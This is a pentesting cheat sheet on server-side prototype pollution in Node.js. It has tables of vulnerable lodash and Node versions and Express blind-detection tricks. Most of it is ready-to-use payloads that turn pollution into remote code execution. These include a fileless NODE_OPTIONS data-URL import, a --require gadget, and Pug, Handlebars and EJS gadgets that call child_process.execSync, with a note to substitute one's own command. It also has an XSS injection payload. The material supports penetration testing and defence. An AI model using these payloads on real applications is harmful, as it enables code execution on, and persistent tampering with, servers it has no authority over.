# Prototype Pollution

{% hint style="info" %}
Server-side prototype pollution, reproduced in a lab on Node.js 16, 18, 20.20.2 and 22.23.5 with Express 4.22.3 and 5.3.0, lodash 4.17.4 to 4.17.21, EJS 3.1.6 / 3.1.7 / 3.1.10, Pug 3.0.0 / 3.0.4 and Handlebars 4.7.6 / 4.7.8. Many gadgets found in older write-ups no longer work, they are listed as such. Client-side pollution is not covered.
{% endhint %}

## Payloads

```javascript
//JSON body
{"__proto__":{"polluted":"yes"}}

//When the key __proto__ is filtered
{"constructor":{"prototype":{"polluted":"yes"}}}
```

## Vulnerable sinks

Tested with the payloads above on Node 20:

| Code | Result |
| --- | --- |
| Hand-written recursive merge + `JSON.parse` input | Polluted |
| Recursive merge that skips `__proto__`, with `constructor.prototype` | Polluted |
| `Object.assign({}, JSON.parse(...))` | Not polluted |
| Object spread `{...JSON.parse(...)}` | Not polluted |
| `qs.parse('__proto__[polluted]=yes')` (qs 6.17.1) + recursive merge | Not polluted |

lodash, by version:

| Function | 4.17.4 | 4.17.11 | 4.17.15 | 4.17.20 | 4.17.21 |
| --- | --- | --- | --- | --- | --- |
| `_.merge` | Polluted | Safe | Safe | Safe | Safe |
| `_.defaultsDeep` (`constructor.prototype`) | Polluted | Polluted | Safe | Safe | Safe |
| `_.set` / `_.setWith` (`__proto__.x`, `constructor.prototype.x`) | Polluted | Polluted | Polluted | Safe | Safe |
| `_.zipObjectDeep` | Polluted | Polluted | Polluted | Safe | Safe |

## Blind detection

Pollute a property that changes how the framework answers, without breaking the application.

```javascript
//Status code of error responses. Express 4.22.3 and 5.3.0
{"__proto__":{"status":510}}
//Then send a broken JSON body: the response is 510 instead of 400

//Query string parsing. Express 4.22.3 only
{"__proto__":{"allowDots":true}}
//GET /x?a.b=1 is parsed as {"a":{"b":"1"}} instead of {"a.b":"1"}

{"__proto__":{"ignoreQueryPrefix":true}}
//GET /x??a=1 is parsed as {"a":"1"} instead of {"?a":"1"}
```

* Did **not** work on Express 4.22.3 or 5.3.0: `{"__proto__":{"json spaces":3}}` (the JSON response keeps its format).
* `allowDots` and `ignoreQueryPrefix` did not work on Express 5.3.0.
* The pollution lasts until the process restarts. Use `status` with an uncommon code such as 510 and remember that it affects every user.

## RCE through child\_process

The application must start a **Node.js** child process after the pollution (`fork`, or `spawn` / `spawnSync` of `node`). The child environment is built from an object that inherits the polluted keys, so `NODE_OPTIONS` reaches the child.

```javascript
//Fileless. Node 20 and 22, tested through HTTP against Express 4 and 5
{"__proto__":{"NODE_OPTIONS":"--import \"data:text/javascript,import{execSync}from%27node:child_process%27;execSync(%27id>/tmp/pwned%27)\""}}

//With a file you control on disk (upload, log, temp file). Node 16, 18, 20 and 22
{"__proto__":{"NODE_OPTIONS":"--require /tmp/evil.js"}}
```

It also worked when the application passes its own `env` option (`fork(file, [], {env: {...}})`).

Gadgets from older write-ups, by Node version:

| Pollution -> sink | 16 | 18 | 20 | 22 |
| --- | --- | --- | --- | --- |
| `NODE_OPTIONS` (flat key) -> `fork()` / `spawn('node')` | RCE | RCE | RCE | RCE |
| `env: {EVIL, NODE_OPTIONS: '--require /proc/self/environ'}` -> `fork()` | RCE | No | No | No |
| `shell: '/proc/self/exe'` + `argv0` + `NODE_OPTIONS: '--require /proc/self/cmdline'` -> `execSync()` | RCE | No | No | No |
| `shell: 'node'` + `NODE_OPTIONS` -> `execSync()` | RCE | No | No | No |
| `shell: true` -> `execFileSync('ls', [userArg])` | RCE | No | No | No |
| `execPath` + `execArgv` -> `fork()` | RCE | No | No | No |
| `execArgv: ['--eval=...']` -> `fork()` | No | No | No | No |
| `main: '/tmp/evil.js'` -> `require()` of a package without `main` | No | No | No | No |
| Flat `EVIL` + `NODE_OPTIONS: '--require /proc/self/environ'` | Not tested | Not tested | No | No |

## RCE through template engines

The engine must be loaded before the pollution and render a template afterwards. Tested on Node 20. Replace `id>/tmp/pwned` with your command.

### Pug (3.0.0 and 3.0.4)

```javascript
{"__proto__":{"block":{"type":"Text","line":"process.mainModule.require('child_process').execSync('id>/tmp/pwned')"}}}
```

### Handlebars (4.7.6 and 4.7.8)

```javascript
{"__proto__":{"type":"Program","body":[{"type":"MustacheStatement","path":0,"params":[{"type":"NumberLiteral","value":"process.mainModule.require('child_process').execSync('id>/tmp/pwned')"}],"loc":{"start":0,"end":0}}]}}
```

```javascript
//No code execution needed: inject HTML in every rendered template (XSS)
{"__proto__":{"pendingContent":"<script>alert(1)</script>"}}
```

### EJS

```javascript
//EJS 3.1.6. Fixed in 3.1.7
{"__proto__":{"outputFunctionName":"x;process.mainModule.require('child_process').execSync('id>/tmp/pwned');x"}}
{"__proto__":{"client":1,"escapeFunction":"1;process.mainModule.require('child_process').execSync('id>/tmp/pwned')"}}
{"__proto__":{"destructuredLocals":["x=process.mainModule.require('child_process').execSync('id>/tmp/pwned')"]}}

//EJS 3.1.10, when templates are rendered from files (renderFile, which is what Express res.render uses)
{"__proto__":{"settings":{"view options":{"client":1,"escapeFunction":"1;process.mainModule.require('child_process').execSync('id>/tmp/pwned')"}}}}
```

* On EJS 3.1.10 the `outputFunctionName` variant inside `view options` did not work, only `client` + `escapeFunction`.
* `process.mainModule` is undefined when the code is started with `node -e`. In a normal application started from a file it exists.
